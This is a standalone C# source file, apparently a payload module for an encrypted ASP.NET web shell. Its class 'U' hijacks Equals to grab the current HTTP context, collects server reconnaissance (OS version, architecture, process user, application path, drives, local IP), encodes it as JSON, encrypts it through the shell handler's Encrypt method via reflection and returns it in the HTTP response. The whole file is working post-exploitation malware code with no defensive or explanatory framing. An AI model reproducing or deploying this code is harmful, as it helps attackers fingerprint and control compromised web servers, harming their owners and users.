using System;
using System.Web;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
using System.IO;
using System.Diagnostics;
using System.Collections;
using System.Net;
using System.Net.Sockets;
public class U
{
    static HttpContext C;
    static object T;
    static string B(string s) { return Convert.ToBase64String(Encoding.UTF8.GetBytes(s)); }
    static void Out(string json)
    {
        MethodInfo enc = T.GetType().GetMethod("Encrypt", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);
        byte[] r = (byte[])enc.Invoke(T, new object[] { Encoding.UTF8.GetBytes(json) });
        C.Response.OutputStream.Write(r, 0, r.Length);
        C.Response.OutputStream.Flush();
    }
    public override bool Equals(object o)
    {
        C = HttpContext.Current;
        T = (o is HttpContext) ? ((HttpContext)o).Handler : o;
        try
        {
            string os = "winnt " + Environment.OSVersion.Version;
            string arch = Environment.Is64BitProcess ? "x64" : "x86";
            string path = AppDomain.CurrentDomain.BaseDirectory;
            StringBuilder dl = new StringBuilder();
            foreach (DriveInfo d in DriveInfo.GetDrives())
            {
                try { if (d.IsReady) { if (dl.Length > 0) { dl.Append(","); } dl.Append(d.Name); } } catch { }
            }
            string user = Environment.UserName;
            string localIp = "";
            try
            {
                foreach (IPAddress a in Dns.GetHostAddresses(Dns.GetHostName()))
                {
                    if (a.AddressFamily == AddressFamily.InterNetwork) { localIp = a.ToString(); break; }
                }
            }
            catch { }
            StringBuilder h = new StringBuilder();
            h.Append("<table border=0 cellspacing=6 style='font-family:Consolas,monospace;font-size:13px'>");
            h.Append("<tr><td>OS</td><td>").Append(os).Append("</td></tr>");
            h.Append("<tr><td>Arch</td><td>").Append(arch).Append("</td></tr>");
            h.Append("<tr><td>User</td><td>").Append(user).Append("</td></tr>");
            h.Append("<tr><td>Path</td><td>").Append(path).Append("</td></tr>");
            h.Append("<tr><td>Drives</td><td>").Append(dl.ToString()).Append("</td></tr>");
            h.Append("<tr><td>LocalIP</td><td>").Append(localIp).Append("</td></tr>");
            h.Append("</table>");
            string json = "{\"status\":\"" + B("success") + "\",\"msg\":\"" + B("ok") + "\""
                + ",\"basicInfo\":\"" + B(h.ToString()) + "\""
                + ",\"driveList\":\"" + B(dl.ToString()) + "\""
                + ",\"currentPath\":\"" + B(path) + "\""
                + ",\"osInfo\":\"" + B(os) + "\""
                + ",\"arch\":\"" + B(arch) + "\""
                + ",\"localIp\":\"" + B(localIp) + "\"}";
            Out(json);
        }
        catch (Exception e) { try { Out("{\"status\":\"" + B("fail") + "\",\"msg\":\"" + B(e.Message) + "\"}"); } catch { } }
        return true;
    }
    public override int GetHashCode() { return 1; }
}
